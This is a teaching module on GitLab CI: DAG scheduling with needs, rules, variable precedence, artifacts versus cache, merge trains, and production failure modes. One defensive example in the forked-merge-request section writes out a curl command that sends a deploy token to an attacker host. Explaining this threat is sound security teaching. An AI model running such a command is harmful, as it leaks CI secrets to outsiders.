# Module 02: GitLab CI Execution Model: Stages vs Needs DAG, Workflow Rules, Variable Precedence, Artifacts, and Merge Trains

> **Primary sources:** GitLab CI/CD YAML Reference ([Job Control, `needs`, `rules`, and Variables](https://docs.gitlab.com/ci/yaml/)); GitLab Architecture Documentation ([`Ci::Pipeline` and `Ci::Build` State Machines](https://docs.gitlab.com/development/cicd/index.html)); GitLab Merge Trains & Merged Results Documentation (GitLab 19.x).
>
> **Executable proof:** [`examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts`](../examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts) asserts topological DAG sorting and cycle detection, rule and workflow guardrails, artifact and cache guardrails, and the 15-tier variable precedence engine including non-overridable predefined variables.

---

## 1. Formal Foundations: The GitLab CI Execution Model

A continuous integration pipeline is fundamentally a computational job dependency graph executed over a distributed cluster of worker nodes. GitLab CI supports two distinct execution models: the classical synchronous stage barrier model and the asynchronous Directed Acyclic Graph (DAG) model.

```mermaid
flowchart LR
    subgraph StageModel["Classical Stage-Barrier Execution Model"]
        direction TB
        subgraph StageBuild["Stage: Build"]
            B1["Build Frontend (4m)"]
            B2["Build Backend (8m)"]
        end
        subgraph StageTest["Stage: Test (Blocked until all Builds Finish)"]
            T1["Frontend Unit (2m)"]
            T2["Backend Integration (15m)"]
        end
        subgraph StageDeploy["Stage: Deploy (Blocked until all Tests Finish)"]
            D1["Deploy Staging (3m)"]
        end
        B1 & B2 -->|"Synchronous Barrier"| T1 & T2
        T1 & T2 -->|"Synchronous Barrier"| D1
    end
```

```mermaid
flowchart LR
    subgraph DAGModel["Asynchronous Directed Acyclic Graph (needs)"]
        direction TB
        DAG_B1["Build Frontend (4m)"]
        DAG_B2["Build Backend (8m)"]
        DAG_T1["Frontend Unit (2m)"]
        DAG_T2["Backend Integration (15m)"]
        DAG_D1["Deploy Staging (3m)"]

        DAG_B1 -->|"needs"| DAG_T1
        DAG_B2 -->|"needs"| DAG_T2
        DAG_T1 & DAG_T2 -->|"needs"| DAG_D1
    end
```

### 1.1 The Synchronous Stage Barrier Model

In the synchronous stage model, a pipeline defines an ordered sequence of stages:

$$S = (s_1, s_2, \dots, s_k)$$

Every job $j \in J$ is assigned to exactly one stage $\sigma(j) \in S$. The execution semantics enforce a global barrier synchronization: no job in stage $s_{i+1}$ can transition to the `pending` or `running` state until every job in stage $s_i$ has completed with `status = SUCCESS` (or `status = FAILED` with `allow_failure = true`).

Let $J(s) = \{ j \in J \mid \sigma(j) = s \}$ be the set of jobs in stage $s$, and let $\tau(j)$ denote the execution duration of job $j$. Assuming infinite runner capacity, the latency of stage $s$ is governed by its slowest job (the straggler):

$$L(s) = \max_{j \in J(s)} \tau(j)$$

The total pipeline latency under the synchronous stage barrier model is the direct sum of stage maxima:

$$L_{\text{stage-pipeline}} = \sum_{i=1}^k \max_{j \in J(s_i)} \tau(j)$$

Under this model, fast jobs are artificially delayed. In the diagram above, `Build Frontend` finishes in 4 minutes, but `Frontend Unit` cannot begin until minute 8 because `Build Backend` takes 8 minutes.

### 1.2 The Asynchronous Directed Acyclic Graph (DAG) Model

The DAG execution model decouples job dispatch from stage barriers using the `needs:` keyword. A pipeline is modeled as a directed acyclic graph $G = (J, E)$, where vertices $J$ represent individual jobs and directed edges $(u, v) \in E$ represent explicit causal prerequisites ($v \text{ needs } u$).

A job $v$ transitions to the `pending` state immediately when all immediate predecessors in the graph complete successfully:

$$\text{Ready}(v) \iff \forall u \in \text{Parents}(v), \quad \text{Status}(u) = \text{SUCCESS}$$

The start time $\text{start}(v)$ of job $v$ is determined strictly by the maximum completion time of its prerequisites:

$$\text{start}(v) = \max_{u \in \text{Parents}(v)} \text{finish}(u)$$

Total pipeline duration is bounded by the graph's **critical path** (the longest weighted path from source to sink):

$$L_{\text{DAG}} = \max_{p \in \text{Paths}(G)} \sum_{j \in p} \tau(j)$$

In the DAG example, `Frontend Unit` starts immediately at minute 4, and `Deploy Staging` begins as soon as its real dependencies finish, drastically reducing end-to-end pipeline latency.

---

## 2. Job Lifecycle and the Internal State Machine

Every job (`Ci::Build` in GitLab Rails) transitions through a deterministic finite automaton (DFA) managed by PostgreSQL transactions and Redis queue events.

```mermaid
stateDiagram-v2
    [*] --> created: Pipeline Compiled
    created --> pending: Prerequisites Met / Enqueued
    pending --> running: Leased by Runner
    running --> success: Exit Code 0 & Artifacts Uploaded
    running --> failed: Exit Code != 0 / OOM / Timeout
    running --> canceled: User / Auto-Cancel via Interruptible
    created --> manual: when=manual
    manual --> pending: Operator Triggers Job
    created --> skipped: Upstream Failed / Rules Excluded
    failed --> [*]
    success --> [*]
    canceled --> [*]
    skipped --> [*]
```

### 2.1 State Transition Invariants

1. **`created`**: The job record is instantiated in the database during pipeline compilation. If the job has unmet dependencies or is in a future stage without `needs:`, it remains in `created`.
2. **`pending`**: All causal prerequisites have completed successfully. The job enters the PostgreSQL queue table (`ci_pending_builds`) where it is eligible for polling runners.
3. **`running`**: A runner has leased the build token via `POST /api/v4/jobs/request`. A heartbeat timer updates `updated_at` every 30 seconds. If the runner drops off without renewing the lease within the timeout window, the job transitions to `failed` (`stuck_or_timeout`).
4. **`success`**: The runner process returned exit code 0, and all declared artifacts and reports were successfully uploaded to object storage.
5. **`failed`**: The job script returned a non-zero exit code, exceeded `timeout:`, exhausted runner memory (OOMKilled), or failed artifact upload. If `allow_failure: true` is set, downstream dependencies treat this failure as a non-blocking completion.
6. **`canceled` / `skipped`**: The job was canceled by a user, superseded by a newer pipeline on the same branch via `interruptible: true`, or skipped because an upstream prerequisite failed.

---

## 3. Workflow Rules and Job Rules (`workflow:rules` vs. `rules:`)

GitLab 19 strictly enforces declarative rule evaluation. Legacy `only/except` syntax is deprecated and cannot be mixed with `rules:`.

### 3.1 Rule Evaluation Semantics

Rules are evaluated as an ordered list of clauses. The evaluation engine applies **first-match semantics**: the first rule whose condition evaluates to `true` determines whether the job is included in the pipeline and under what conditions (`when: on_success`, `when: manual`, `when: delayed`, `when: never`).

```mermaid
flowchart TD
    StartRule["Evaluate Rule Clause"] --> CheckIf{"if: condition matches?"}
    CheckIf -->|"No"| NextRule["Evaluate Next Clause"]
    CheckIf -->|"Yes"| CheckChanges{"changes: specified?"}
    CheckChanges -->|"No"| ApplyWhen["Apply 'when:' Directive (default: on_success)"]
    CheckChanges -->|"Yes"| EvalDiff{"Paths modified in Git Diff?"}
    EvalDiff -->|"Yes"| ApplyWhen
    EvalDiff -->|"No"| NextRule
    NextRule -->|"Exhausted all rules"| DefaultDeny["Exclude Job (when: never)"]
```

### 3.2 Top-Level `workflow:rules` vs. Job-Level `rules:`

- **`workflow:rules`**: Governs whether the entire pipeline is instantiated. If the matching clause evaluates to `when: never`, GitLab does not create a pipeline record, saving database overhead and runner polling cycles.
- **Job-level `rules:`**: Governs whether an individual job within an instantiated pipeline is included in the execution graph.

```yaml
# Top-level workflow rules: prevent redundant branch pipelines when MR is open
workflow:
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
    - if: '$CI_COMMIT_BRANCH && $CI_OPEN_MERGE_REQUESTS'
      when: never
    - if: '$CI_COMMIT_BRANCH'

# Job-level rules: conditional execution based on path changes and branches
test-frontend:
  stage: test
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
      changes:
        paths:
          - 'frontend/**/*'
          - 'package.json'
          - 'package-lock.json'
        compare_to: 'refs/heads/main'
      when: on_success
    - if: '$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH'
      when: on_success
    - when: never
  script:
    - npm test
```

> [!WARNING]
> In branch pipelines (as opposed to Merge Request pipelines), `rules:changes` without an explicit `compare_to:` directive compares the current commit against its immediate Git parent (`HEAD~1`). If a developer pushes a branch with five commits, `changes:` only inspects the fifth commit! In Merge Request pipelines, `rules:changes` automatically compares against the target branch tip. Always specify `compare_to:` when evaluating `changes:` outside of merge request pipelines.

---

## 4. Variable Precedence Hierarchy

Variables in GitLab CI customize pipeline execution across multiple scopes (policy, pipeline, project, group, instance, dotenv, YAML, deployment, predefined). When multiple variables share the same key, GitLab resolves the collision using a 15-tier precedence hierarchy ranked from highest priority to lowest. This track expands GitLab's documented [CI/CD variable precedence](https://docs.gitlab.com/ci/variables/#cicd-variable-precedence) order into 15 explicit tiers: the four YAML sources are listed separately, and project and group settings are split between a matching environment scope and the unscoped `*` default so each source is addressable.

```mermaid
flowchart TD
    V1["1. Pipeline / Scan Execution Policy Variables (Highest)"] --> V2["2. Manual Job Variables"]
    V2 --> V3["3. Pipeline Variables: Run new pipeline, schedules, pipelines API, triggers API, ci.variable push, upstream pipeline"]
    V3 --> V4["4. Project Variables (Environment-Scoped, Most Specific Match)"]
    V4 --> V5["5. Project Variables (Unscoped *)"]
    V5 --> V6["6. Group Variables (Environment-Scoped, Closest Subgroup)"]
    V6 --> V7["7. Group Variables (Unscoped *)"]
    V7 --> V8["8. Instance Variables"]
    V8 --> V9["9. dotenv Report Variables from dependencies or needs"]
    V9 --> V10["10. Job rules:variables"]
    V10 --> V11["11. Job variables"]
    V11 --> V12["12. workflow:rules:variables"]
    V12 --> V13["13. Root-Level (Global) variables"]
    V13 --> V14["14. Deployment Variables"]
    V14 --> V15["15. Predefined Variables (Lowest)"]
```

| Precedence Tier | Variable Source | Security & Scope Controls | Override Behaviour |
| :-- | :-- | :-- | :-- |
| **1 (Highest)** | Pipeline execution policy or scan execution policy variables | Applies only to jobs the policy adds to a pipeline, not to other jobs | Policy-injected jobs only |
| **2** | Manual job variables, set when running a manual job | Captured from the manual job form or API call | Overrides pipeline variables and all lower tiers |
| **3** | Pipeline variables from the Run new pipeline page, pipeline schedules, pipelines API, triggers API, the `ci.variable` push option, or an upstream pipeline | Passed per invocation; pipeline-variable use can be restricted by minimum role | Overrides project, group, instance, dotenv, and YAML values |
| **4** | Project variables with an environment scope matching the job's environment | Protected / Masked; scope matches a specific environment or wildcard | Matching scoped value overrides the unscoped `*` project variable |
| **5** | Project variables with the unscoped `*` default | Protected / Masked / Hidden; Maintainer role required to edit | Overrides group, instance, dotenv, and YAML values |
| **6** | Group variables with an environment scope matching the job's environment | Protected / Masked; closest subgroup wins | Matching scoped value overrides the unscoped `*` group variable |
| **7** | Group variables with the unscoped `*` default | Protected / Masked; closest subgroup wins | Overrides instance, dotenv, and YAML values |
| **8** | Instance variables | Admin-managed; Protected / Masked | Overrides dotenv and YAML values |
| **9** | Variables from `dotenv` reports in jobs listed in `dependencies` or `needs` | Produced by upstream job artifacts | Overrides YAML values |
| **10** | `rules:variables` in the job | Committed to source repository | Highest-priority YAML source |
| **11** | `variables:` in the job | Committed to source repository | Overrides `workflow:rules:variables` and root-level `variables:` |
| **12** | `workflow:rules:variables` | Committed to source repository | Applies when the workflow rule matches |
| **13** | Root-level (global) `variables:` in `.gitlab-ci.yml` (called default variables in GitLab's precedence docs; not a `default: variables:` key) | Committed to source repository; after `extends`/`include` merge | Lowest-priority YAML source |
| **14** | Deployment variables | Injected by environment deployment integration | Overrides predefined variables |
| **15 (Lowest)** | Predefined variables (`CI_COMMIT_SHA`, `CI_JOB_ID`) | Injected by GitLab Rails / Runner runtime | Not fully lowest: `CI_ENVIRONMENT_ID`, `CI_ENVIRONMENT_SLUG`, `CI_ENVIRONMENT_URL`, and `CI_PAGES_URL` cannot be overridden |

### 4.1 Masked and Protected Variables Invariants

- **Protected Variables**: Only injected into jobs running on **protected branches** (e.g., `main`) or **protected tags** (e.g., `v*`). Jobs executing on untrusted feature branches cannot view or read protected variables, preventing secret exfiltration via malicious Merge Requests.
- **Masked Variables**: Filtered from job execution console logs. To satisfy the masking engine, the variable value must match strict requirements:
  - Must be a single line with no spaces.
  - Must be at least 8 characters long.
  - Must not match the name of an existing predefined or custom CI/CD variable.
  - When **Expand variable reference** is enabled, contain only alphanumeric characters plus `_ : @ - + . ~ = /`; when expansion is disabled, any characters can be used.
  - If a secret contains raw JSON or PEM-encoded private keys, it cannot be masked natively; it must be stored as a **File-type Variable** or base64-encoded.

---

## 5. Artifacts vs. Cache: Memory and Storage Hierarchy

Engineers frequently conflate GitLab CI **Artifacts** and **Caches**. They operate at completely different layers of the infrastructure stack with distinct durability and consistency guarantees.

```mermaid
flowchart TD
    subgraph Job1["Job 1: Build Workspace"]
        FS1["Ephemeral Build Filesystem"]
        FS1 -->|"Extract node_modules"| CacheUpload["Upload Cache Archive to Object Store (S3)"]
        FS1 -->|"Pack dist/ bundle"| ArtifactUpload["Upload Immutable Artifact to GitLab Server"]
    end

    subgraph StorageLayer["Remote Storage Subsystems"]
        S3Cache[("Distributed Cache Bucket (MinIO / S3)\nKey: cache-branch-main\nEphemeral / Best Effort")]
        GitLabArt[("GitLab Artifact Store\nImmutable / Checksummed\nDownloadable via UI & API")]
    end

    CacheUpload -.->|"Best-effort"| S3Cache
    ArtifactUpload -->|"Guaranteed Transfer"| GitLabArt

    subgraph Job2["Job 2: Test / Deploy Workspace"]
        S3Cache -.->|"Download & Restore"| CacheRestore["Restore node_modules (Optional)"]
        GitLabArt -->|"Download & Extract"| ArtifactRestore["Extract dist/ (Deterministic)"]
        CacheRestore --> FS2["Ephemeral Test Filesystem"]
        ArtifactRestore --> FS2
    end
```

### 5.1 Comparative Architecture Matrix

| Architectural Property | CI/CD Artifacts (`artifacts:`) | CI/CD Cache (`cache:`) |
| :-- | :-- | :-- |
| **Primary Purpose** | Deterministic, immutable handoff of build outputs between pipeline stages | Ephemeral acceleration of compilation/dependency downloads across pipeline runs |
| **Consistency Guarantee** | **Strictly Consistent**: Guaranteed to be uploaded and downloaded; pipeline fails if upload fails | **Best-Effort / Eventual**: Pipeline proceeds even if cache download or upload misses or fails |
| **Storage Location** | GitLab Object Storage (coordinator managed); retained per pipeline | S3/MinIO bucket configured on GitLab Runner; shared across runner pool |
| **Retention Policy** | Controlled by `expire_in:` (e.g., `1 hour`, `1 week`, `never`); tracked by database | Managed by S3 lifecycle rules / runner cache pruning; can vanish at any time |
| **Cross-Pipeline Sharing** | No; scoped strictly to a single pipeline instance (unless accessed via API) | Yes; shared across multiple pipelines matching the `cache:key` |
| **Security Scope** | Inherits pipeline and job access controls; downloadable from web UI | Must not store sensitive credentials; accessible by any job with matching cache key |

### 5.2 Artifact Handoff Semantics in DAG Pipelines

By default in classical stage pipelines, each job automatically downloads artifacts from all jobs in previous stages. However, **in a DAG pipeline using `needs:`**, GitLab alters this behavior:

```yaml
build-app:
  stage: build
  script: npm run build
  artifacts:
    paths: [dist/]

test-lint:
  stage: test
  script: npm run lint
  artifacts:
    paths: [lint.log]

deploy-app:
  stage: deploy
  needs:
    - job: build-app
      artifacts: true # Only downloads dist/ from build-app; ignores test-lint!
  script: ./deploy.sh dist/
```

> [!IMPORTANT]
> When a job specifies `needs: [...]`, it downloads artifacts **only** from the jobs explicitly listed in its `needs:` array. It completely ignores artifacts from earlier stages unless they are declared in `needs:` or `dependencies:`.

---

## 6. Merge Trains and Pipelines-for-Merged-Results

In high-concurrency engineering repositories, multiple developers merge branches into `main` simultaneously. This creates a critical race condition known as **semantic merge conflicts**.

### 6.1 The Semantic Merge Race Condition

Suppose developer Alice branches at commit $C_0$ and modifies function signature `calculateTax(amount, rate)`. Her pipeline passes on her branch. Simultaneously, developer Bob branches from $C_0$ and adds a caller `calculateTax(100)`. Bob's pipeline also passes on his branch. When both branches are merged into `main`, Git performs a clean text merge without conflict markers. However, the application crashes at runtime in production due to a signature mismatch.

```mermaid
flowchart TD
    C0["Base Commit C0 (main)"] --> Alice["Alice: updates calculateTax(amount, rate)"]
    C0 --> Bob["Bob: adds call calculateTax(100)"]
    Alice --> MergeA["Merge Alice to main (Commit C1)"]
    Bob --> MergeB["Merge Bob to main (Commit C2)"]
    MergeA --> ProductionCrash["Production Crash! Text merge clean, semantic invariant broken!"]
    MergeB --> ProductionCrash
```

### 6.2 Pipelines for Merged Results

To eliminate semantic drift before merging, GitLab provides **Pipelines for Merged Results**. Instead of testing the tip of the feature branch (`refs/heads/feature`), GitLab dynamically creates an ephemeral merge ref:

$$\text{Ref}_{\text{merged}} = \text{Merge}(\text{refs/heads/target}, \text{refs/heads/source})$$

The pipeline executes entirely against $\text{Ref}_{\text{merged}}$. If the combined state fails tests, the Merge Request is blocked from merging.

### 6.3 Merge Trains: Speculative Concurrency Queuing

While Merged Results prevent broken code, sequential merges throttle delivery throughput: if each pipeline takes 30 minutes, a team can merge at most two MRs per hour. **Merge Trains** solve this through **speculative parallel execution**.

```mermaid
flowchart LR
    subgraph SpeculativeQueue["Speculative Merge Train Pipeline Queue"]
        direction TB
        M0["Current main Tip: Commit C0"]
        T1["Train Car 1: MR-101 merged onto C0\n(Testing: C0 + MR101)"]
        T2["Train Car 2: MR-102 merged speculatively\n(Testing: C0 + MR101 + MR102)"]
        T3["Train Car 3: MR-103 merged speculatively\n(Testing: C0 + MR101 + MR102 + MR103)"]

        M0 --> T1
        T1 --> T2
        T2 --> T3
    end
```

When MR-101, MR-102, and MR-103 join the Merge Train simultaneously:

1. **Car 1 (MR-101)** evaluates against $C_0 \oplus \text{MR}_{101}$.
2. **Car 2 (MR-102)** speculatively assumes MR-101 will succeed and evaluates against $(C_0 \oplus \text{MR}_{101}) \oplus \text{MR}_{102}$.
3. **Car 3 (MR-103)** speculatively evaluates against $((C_0 \oplus \text{MR}_{101}) \oplus \text{MR}_{102}) \oplus \text{MR}_{103}$.

**The Derailment Recovery Invariant**: If Car 1 passes, it immediately merges to `main`, and Car 2 becomes the new train head with zero delay. If Car 2 fails, Car 2 is ejected from the train. Car 3 is automatically aborted, rebased onto Car 1 ($C_0 \oplus \text{MR}_{101} \oplus \text{MR}_{103}$), and a new pipeline is dispatched without human intervention.

---

## 7. CLRS-Style Pseudocode: DAG Scheduler & Variable Precedence Resolver

Below are the formal algorithms executing topological job dispatch and hierarchical variable precedence resolution.

### 7.1 Asynchronous DAG Job Dispatch Engine

<!-- algorithm: SCHEDULE-DAG-JOBS lib=../examples/ts/lib/gitlab-ci-model.ts#buildPipelineDAG -->

```text
SCHEDULE-DAG-JOBS(JobGraph, CompletedJobs, RunningJobs, AvailableRunners)
1   // JobGraph G = (V, E), where edge (u, v) in E means v needs u
2   readyQueue = EMPTY-FIFO-QUEUE()
3
4   // invariant: For every job v in JobGraph.V, v is enqueued into readyQueue
5   // if and only if all of its causal prerequisites are in CompletedJobs with status SUCCESS,
6   // and v is neither currently running nor already completed.
7   for each v in JobGraph.V
8       if v in CompletedJobs or v in RunningJobs
9           continue
10      prereqs = PARENTS(JobGraph, v)
11      allPrereqsSucceeded = TRUE
12      for each u in prereqs
13          if u not in CompletedJobs or CompletedJobs[u].STATUS != "SUCCESS"
14              allPrereqsSucceeded = FALSE
15              break
16      if allPrereqsSucceeded == TRUE
17          ENQUEUE(readyQueue, v)
18
19  // Allocate ready jobs to available runner workers
20  while not IS-EMPTY(readyQueue) and not IS-EMPTY(AvailableRunners)
21      jobToDispatch = DEQUEUE(readyQueue)
22      runner = DEQUEUE(AvailableRunners)
23      filteredArtifacts = RESOLVE-JOB-ARTIFACTS(jobToDispatch, CompletedJobs)
24      DISPATCH-JOB-TO-RUNNER(runner, jobToDispatch, filteredArtifacts)
25      INSERT(RunningJobs, jobToDispatch)
26
27  return RunningJobs
```

**Optimizations:** Maintaining an in-degree counter turns cycle detection and dispatch into O(V + E) instead of repeated DFS scans; batching ready jobs into one queue preserves dependency order.

Implementation: [`examples/ts/lib/gitlab-ci-model.ts`](../examples/ts/lib/gitlab-ci-model.ts)

### 7.2 Fifteen-Tier Variable Precedence Resolver

The resolver mirrors the 15-tier hierarchy of [Section 4](#4-variable-precedence-hierarchy): tier 1 is policy variables, tier 3 is pipeline variables, and tier 15 is predefined variables, with manual job variables at tier 2.

<!-- algorithm: RESOLVE-VARIABLES lib=../examples/ts/lib/gitlab-ci-model.ts#resolveVariablePrecedence -->

```text
RESOLVE-VARIABLES(JobDef, PipelineEvent, ScopeHierarchy)
// invariant: finalVariables maps each key at its highest-precedence processed tier; non-overridable predefined keys keep tier 15.
1   // ScopeHierarchy contains the 15 tiers of Section 4, from policy (1) to predefined (15)
2   NON_OVERRIDABLE = {CI_ENVIRONMENT_ID, CI_ENVIRONMENT_SLUG, CI_ENVIRONMENT_URL, CI_PAGES_URL}
3   finalVariables = EMPTY-DICTIONARY()
4
5   // WRITE(k, v): if k in NON_OVERRIDABLE and k was written at tier 15, keep existing; else finalVariables[k] = v
6   // Precedence tiers from lowest (15) to highest (1); higher tiers overwrite lower tiers through WRITE.
7
8   // Tier 15: Predefined System Variables (the four NON_OVERRIDABLE keys are locked once written)
9   for each (k, v) in GET-PREDEFINED-VARIABLES(PipelineEvent)
10      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
11
12  // Tier 14: Deployment Variables
13  for each (k, v) in GET-DEPLOYMENT-VARIABLES(PipelineEvent)
14      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
15
16  // Tiers 13, 12, 11, 10: YAML sources, lowest to highest; tier 13 is root-level (global) variables, called default variables in the precedence docs
17  for each (k, v) in PipelineEvent.ROOT_GLOBAL_YAML_VARIABLES
18      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
19  for each (k, v) in PipelineEvent.WORKFLOW_RULES_YAML_VARIABLES
20      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
21  for each (k, v) in JobDef.YAML_VARIABLES
22      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
23  for each (k, v) in JobDef.RULES_YAML_VARIABLES
24      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
25
26  // Tier 9: dotenv Report Variables from jobs in dependencies or needs
27  for each (k, v) in JobDef.DOTENV_VARIABLES
28      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
29
30  // Tiers 8, 7, 6, 5, 4: Instance, Group unscoped, Group env-scoped, Project unscoped, Project env-scoped
31  for each tier in [ScopeHierarchy.INSTANCE, ScopeHierarchy.GROUP, ScopeHierarchy.GROUP_ENV, ScopeHierarchy.PROJECT, ScopeHierarchy.PROJECT_ENV]
32      for each varDef in tier.VARIABLES_ORDERED_LEAST_TO_MOST_SPECIFIC
33          if varDef.PROTECTED == TRUE and PipelineEvent.IS_PROTECTED_REF == FALSE
34              continue // Skip protected variables on untrusted refs
35          WRITE(varDef.KEY, { VALUE: varDef.VALUE, PROTECTED: varDef.PROTECTED, MASKED: varDef.MASKED })
36
37  // Tier 3: Pipeline Variables (Run new pipeline UI, schedule, pipelines API, triggers API, ci.variable push, upstream pipeline)
38  for each (k, v) in PipelineEvent.PIPELINE_VARIABLES
39      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
40
41  // Tier 2: Manual Job Variables
42  for each (k, v) in PipelineEvent.MANUAL_JOB_VARIABLES
43      WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
44
45  // Tier 1: Policy Variables (only for jobs a policy adds to the pipeline)
46  if JobDef.ADDED_BY_POLICY == TRUE
47      for each (k, v) in PipelineEvent.POLICY_VARIABLES
48          WRITE(k, { VALUE: v, PROTECTED: FALSE, MASKED: FALSE })
49
50  return finalVariables
```

**Optimizations:** One lowest-to-highest pass over the 15 tiers is O(total variable occurrences); writing through a locked set for non-overridable keys avoids a second scan. Trade-off: the caller materializes the full scope hierarchy.

---

## 8. Then vs. Now: Evolution of GitLab CI Execution Mechanics

| Dimension | Legacy GitLab CI (< 14.x) | Modern GitLab 19+ Paradigm | Technical Driver |
| :-- | :-- | :-- | :-- |
| **Pipeline Scheduling** | Strictly sequential stages (`stages: [build, test, deploy]`) | Asynchronous DAG (`needs: [...]`) with critical-path optimization | Eliminates idle runner waiting behind unrelated straggler jobs in identical stages. |
| **Job Filtering** | `only: [master, tags]` and `except: [schedules]` | Declarative `rules:` with boolean expressions and `workflow:rules` | `only/except` lacked compound logic, could not query variable state, and had undefined precedence. |
| **Concurrent Merges** | Manual branch rebasing by developers; "Fast-forward merge only" blocking | Speculative Merge Trains with automated derailment ejection | Eliminates manual developer rebase thrashing while preventing semantic merge regressions. |
| **Artifact Scoping** | All earlier stage artifacts downloaded into every subsequent job | Scoped DAG downloads via `needs:artifacts: true/false` and `dependencies:` | Massive network and I/O waste transfering gigabytes of unneeded artifacts to downstream jobs. |
| **Local Verification** | `gitlab-runner exec docker <job>` CLI command | Local emulation using `gitlab-ci-local` container orchestrator | `gitlab-runner exec` was officially deprecated and removed; use `gitlab-ci-local` for local pipeline emulation. |

---

## 9. Exam Delta: GitLab Certified CI/CD Associate & Modern GitLab 19

> [!NOTE]
> **Exam Delta: Certification Traps in Job Execution & Dependencies**
>
> When sitting for the **GitLab Certified CI/CD Associate** or technical architecture assessments, pay strict attention to these nuanced edge cases:
>
> 1. **Default `needs:` Artifact Behavior**: In older training manuals, candidates assume declaring `needs: [job_a]` still downloads artifacts from `job_b` if `job_b` ran in an earlier stage. On modern GitLab, **`needs` overrides default stage artifact inheritance**. Declaring any `needs` on a job causes it to download artifacts **exclusively** from the jobs specified in its `needs` list.
> 2. **`needs: []` Empty Array Semantics**: Setting `needs: []` does not mean "no prerequisites in my stage"; it means "this job has zero dependencies across the entire pipeline and must run immediately at pipeline creation," completely ignoring stage sequence!
> 3. **Variable Precedence Collisions**: Exam questions regularly test the precedence order between Group CI Variables, Project CI Variables, and `.gitlab-ci.yml` `variables:`. Remember: **Project CI/CD variables override Group CI/CD variables, and both override YAML variables.**

---

## 10. Production Failure Modes & Operational Gotchas

### 10.1 DAG Artifact Amnesia: The Missing Upstream Artifact

- **Symptom**: Job `deploy-prod` fails with `FileNotFoundError: dist/bundle.js not found`, even though the earlier job `build-assets` uploaded `dist/` successfully.
- **Root Cause**: `deploy-prod` defines `needs: ["smoke-test"]`. Because `needs:` was specified, GitLab disabled the automatic download of all previous stage artifacts. Because `build-assets` was not listed in `needs:`, its artifacts were omitted.
- **Remediation**: Add `build-assets` directly to `needs:`, or explicitly combine `needs` with `dependencies:`:

```yaml
deploy-prod:
  stage: deploy
  needs:
    - job: smoke-test
      artifacts: false
    - job: build-assets
      artifacts: true
  script:
    - ./deploy.sh dist/
```

### 10.2 Cache Poisoning Across Multiple Branches

- **Symptom**: Builds on the `main` branch intermittently fail with cryptic native compilation errors after a feature branch testing an experimental package version was pushed.
- **Root Cause**: The `.gitlab-ci.yml` configuration used a static, unkeyed cache: `cache:key: "node_modules"`. When the feature branch executed, it uploaded corrupted or experimental binary packages into the shared S3 cache bucket under key `node_modules`, which the `main` pipeline subsequently restored.
- **Remediation**: Key caches dynamically by lockfile checksum and branch reference:

```yaml
default:
  cache:
    key:
      files:
        - package-lock.json
      prefix: ${CI_COMMIT_REF_SLUG}
    fallback_keys:
      - ${CI_DEFAULT_BRANCH}
      - default
    paths:
      - .npm/
    policy: pull-push
```

### 10.3 Merge Train Cascade Derailment

- **Symptom**: Ten engineers queued their Merge Requests in a Merge Train. When Car 1 had an intermittent network timeout during a package install, all 10 pipelines were immediately terminated, sending alert emails to the entire team.
- **Root Cause**: The failure of Car 1 invalidated the speculative baseline for every subsequent car in the train ($C_0 \oplus \text{MR}_1 \oplus \text{MR}_2 \dots$).
- **Remediation**: Configure flaky test retry policies (`retry: 2` on runner network errors). Implement robust health checks to prevent transient infrastructure failures from derailing the train.

### 10.4 Secret Exfiltration via Forked Merge Request Pipelines

- **Symptom**: An external contributor submits an MR from a forked repository that modifies `.gitlab-ci.yml` to execute `curl http://attacker.com?token=$DEPLOY_TOKEN`.
- **Root Cause**: CI/CD variables were not protected, or the project allowed pipeline runs from forks to access parent project variables.
- **Remediation**: Enable "Protect CI/CD variables" and verify that all deployment credentials are restricted to protected branches. In project settings, ensure "Prevent forked pipelines from accessing secrets" is active.

---

## Study Cases: Common Failure Modes vs. Production Practice

**Case 1: A pruned prerequisite fails pipeline creation, it does not skip the dependent job**

- **Naive assumption / failure mode:** Job B declares `needs: [A]` without `optional: true`, job A is excluded by a `rules:` clause for this commit, and the team expects B to be silently skipped while the rest of the pipeline runs.
- **Mechanism and observable signal:** Creation follows [Module 01 §3.2](01-cicd-fundamentals-and-dora.md#32-compilation-and-lifecycle-of-gitlab-ciyml): `when: never` jobs are pruned first, then every non-optional `needs` target must exist in the surviving graph, so creation fails with a config error before any job runs — the observable signal is a creation-failed pipeline with no job rows, not a missing graph node.
- **Production practice and trade-off:** Add `optional: true` only where the dependent genuinely tolerates the prerequisite's absence, otherwise make the prerequisite always exist; the trade-off is that optional needs can hide genuinely missing work.

**Case 2: The same YAML resolves a different environment on `main` and on a merge request branch**

- **Naive assumption / failure mode:** A pipeline-level `variables:` entry such as a deploy environment default is assumed to be the effective value on every ref.
- **Mechanism and observable signal:** Project variables override YAML variables in the precedence tiers of [Section 4](#4-variable-precedence-hierarchy), and protected project variables are injected only on protected refs under [Section 4.1](#41-masked-and-protected-variables-invariants), so `main` resolves the protected project value while a feature branch resolves the YAML default or nothing — observable by echoing the resolved non-secret value per pipeline.
- **Production practice and trade-off:** Assign each key a single intended source per ref class, use environment-scoped or protected variables deliberately, and print the resolved non-secret configuration in a cheap early job; the trade-off is small log noise against silent wrong-environment deploys.

**Case 3: A merge-train car fails on files its own merge request never touched**

- **Naive assumption / failure mode:** A failing test in train car 2 is attributed to merge request 2, and its author starts debugging code they did not change.
- **Mechanism and observable signal:** Car 2 tests the speculative merged ref of the target plus merge requests 1 and 2 under [Section 6.3](#63-merge-trains-speculative-concurrency-queuing); when its path filters use an explicit `compare_to` against the target branch, the diff is computed on that merged ref, so merge request 1's paths enter car 2's change set and merge-request-1-caused failures surface in car 2 — the observable signal is a failure stack naming files outside merge request 2's own diff.
